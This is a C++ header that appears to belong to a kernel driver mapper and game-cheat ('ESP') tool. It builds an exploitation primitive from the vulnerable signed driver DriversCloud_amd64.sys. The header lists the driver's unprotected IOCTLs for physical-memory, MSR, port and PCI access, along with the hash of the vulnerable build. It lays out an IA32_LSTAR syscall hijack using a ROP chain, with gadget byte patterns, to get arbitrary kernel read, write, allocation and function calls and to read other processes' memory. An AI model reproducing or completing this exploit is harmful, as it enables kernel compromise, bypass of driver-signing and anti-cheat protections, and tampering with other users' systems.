#pragma once

// Concrete Primitive for CYBELSOFT DriversCloud_amd64.sys
//
// Exposed IOCTLs (all METHOD_BUFFERED, no security descriptor):
//   0x80FF2010 — Physical memory read via MmMapIoSpace (up to 2 MB)
//   0x80FF2024 — MSR read  (rdmsr)
//   0x80FF2040 — MSR write (wrmsr)
//   0x80FF2000 — Port I/O read
//   0x80FF2004 — Port I/O write
//   0x80FF2008 — PCI config read
//   0x80FF2020 — PCI config write
//
// SHA256 of the known vulnerable build:
//   2bc72d11fa0beda25dc1dbc372967db49bd3c3a3903913f0877bff6792724dfe
//
// This module builds two capabilities from these raw IOCTLs:
//
//   1) Arbitrary kernel read — physical read + page-table walk.
//      Used both by the mapper (to resolve imports) and by the
//      direct "read_process_memory" path the ESP can use in place
//      of a fully-mapped custom driver.
//
//   2) Arbitrary kernel write / alloc / call — IA32_LSTAR hijack.
//      MSR write redirects the syscall handler to a ROP chain on
//      the user stack; the chain calls memmove / ExAllocatePoolWithTag
//      or the target function, restores LSTAR, and returns via iretq.
//      Used only by the mapper.

#include "driver/primitive.h"

#include <cstdint>
#include <cstddef>
#include <optional>

#ifdef _WIN32
#include <windows.h>
#else
// Stubs for compile-checking on non-Windows.
using HANDLE = void*;
using DWORD  = unsigned long;
using ULONG  = unsigned long;
using UCHAR  = unsigned char;
using BOOL   = int;
#define INVALID_HANDLE_VALUE ((HANDLE)(long long)-1)
#pragma pack(push, 1)
struct LARGE_INTEGER { long long QuadPart; };
#pragma pack(pop)
#endif

namespace drv {

// ----- IOCTL codes ----------------------------------------------------------

namespace dc {
    inline constexpr DWORD PHYS_READ  = 0x80FF2010;
    inline constexpr DWORD MSR_READ   = 0x80FF2024;
    inline constexpr DWORD MSR_WRITE  = 0x80FF2040;
    inline constexpr DWORD PORT_READ  = 0x80FF2000;
    inline constexpr DWORD PORT_WRITE = 0x80FF2004;
    inline constexpr DWORD PCI_READ   = 0x80FF2008;
    inline constexpr DWORD PCI_WRITE  = 0x80FF2020;

    inline constexpr ULONG MAX_PHYS_READ = 2'000'000;

    inline constexpr ULONG IA32_LSTAR     = 0xC0000082;
    inline constexpr ULONG IA32_FMASK     = 0xC0000084;
    inline constexpr ULONG IA32_GS_KERNEL = 0xC0000102;
}

// ----- IO buffer structures -------------------------------------------------

#pragma pack(push, 1)

// Physical read — input is phys_addr(8) + size(4). Output reuses the
// buffer: data starts at offset 8 (overwrites the size field).
struct DcPhysReadBuf {
    std::uint64_t phys_addr;
    union {
        std::uint32_t size;         // input
        std::uint8_t  data[1];     // output (variable length)
    };
};

struct DcMsrReadBuf {
    std::uint32_t index;            // input
    std::uint32_t value_low;        // output
    std::uint32_t value_high;       // output
};

struct DcMsrWriteBuf {
    std::uint32_t index;
    std::uint32_t value_low;
    std::uint32_t value_high;
    std::uint8_t  error;            // output
};

#pragma pack(pop)

// ----- ROP gadgets resolved at runtime from ntoskrnl .text ------------------

struct RopGadgets {
    std::uintptr_t entry       = 0;  // stac;ret (0F 01 CB C3) or plain ret (C3)
    std::uintptr_t pop_rcx    = 0;  // 59 C3
    std::uintptr_t pop_rdx    = 0;  // 5A C3
    std::uintptr_t pop_r8     = 0;  // 41 58 C3
    std::uintptr_t pop_rax    = 0;  // 58 C3
    std::uintptr_t wrmsr      = 0;  // 0F 30 C3  (may be zero if not found)
    std::uintptr_t store_rax  = 0;  // 48 89 01 C3  (mov [rcx],rax ; ret)
    std::uintptr_t iretq      = 0;  // 48 CF
    std::uintptr_t memmove    = 0;  // EAT resolve
    std::uintptr_t alloc_pool = 0;  // EAT resolve (ExAllocatePoolWithTag)
    bool has_wrmsr             = false;
    bool ready                 = false;
};

// ----- ASM stub (lstar_stub.asm) --------------------------------------------

// Switches RSP to `rop_stack`, fills the iretq frame slots, then executes
// `syscall`. The ROP chain in ring 0 does the work and returns via iretq
// to the instruction right after the syscall in this stub.
extern "C" void trigger_lstar_rop(
    void*          rop_stack,
    std::uint64_t* iretq_rip_slot,
    std::uint64_t* iretq_rsp_slot,
    std::uint64_t* iretq_rflags_slot
);

// ----- DriversCloudPrimitive ------------------------------------------------

class DriversCloudPrimitive : public Primitive {
public:
    DriversCloudPrimitive();
    ~DriversCloudPrimitive() override;

    // Open device, find system CR3, resolve gadgets.
    // Returns false with a message in `last_error()` on failure.
    bool init();
    const wchar_t* last_error() const { return err_; }

    // --- Primitive interface (used by mapper) ---
    bool           kread (std::uintptr_t kva, void* out, std::size_t n) override;
    bool           kwrite(std::uintptr_t kva, const void* in, std::size_t n) override;
    std::uintptr_t kalloc(std::size_t size) override;
    bool           kcall (std::uintptr_t kva) override;
    const char*    name  () const override;

    // --- Direct process memory read (for the ESP when no custom driver) ---
    bool read_process_memory(DWORD pid, std::uintptr_t va,
                             void* out, std::size_t n);

    // Look up a process's directory table base.
    std::optional<std::uint64_t> get_process_cr3(DWORD pid);

    // Translate a virtual address using the given page directory base.
    std::optional<std::uint64_t> translate(std::uint64_t cr3, std::uint64_t va);

private:
    HANDLE        dev_             = INVALID_HANDLE_VALUE;
    std::uint64_t system_cr3_     = 0;
    std::uintptr_t nt_base_       = 0;
    std::uint64_t  orig_lstar_    = 0;
    RopGadgets     gadgets_       {};
    const wchar_t* err_           = nullptr;

    // Cached target process CR3 (avoid repeated EPROCESS walks)
    DWORD          cached_pid_     = 0;
    std::uint64_t  cached_cr3_    = 0;

    // EPROCESS layout detected at init
    std::uint64_t  system_eproc_  = 0;  // kernel VA of System EPROCESS
    std::uint32_t  off_pid_       = 0;  // UniqueProcessId offset
    std::uint32_t  off_links_     = 0;  // ActiveProcessLinks offset
    static constexpr std::uint32_t kDirTableOff = 0x28; // stable since Vista

    // --- Raw IO wrappers ---
    bool phys_read (std::uint64_t pa, void* out, std::size_t n);
    bool msr_read  (ULONG index, std::uint64_t& value);
    bool msr_write (ULONG index, std::uint64_t value);

    // --- Setup helpers ---
    std::optional<std::uint64_t> scan_system_cr3();
    bool resolve_ntoskrnl();
    bool detect_eprocess_layout();
    bool scan_gadgets();

    // --- LSTAR hijack internals ---
    // Call `func(a1,a2,a3,a4)` in ring 0 via ROP chain. Returns RAX.
    std::optional<std::uint64_t> lstar_call(
        std::uintptr_t func,
        std::uint64_t a1 = 0, std::uint64_t a2 = 0,
        std::uint64_t a3 = 0, std::uint64_t a4 = 0);

    // Helper: resolve an ntoskrnl export's kernel VA via usermode copy.
    std::uintptr_t resolve_export(const char* fn_name);
};

} // namespace drv
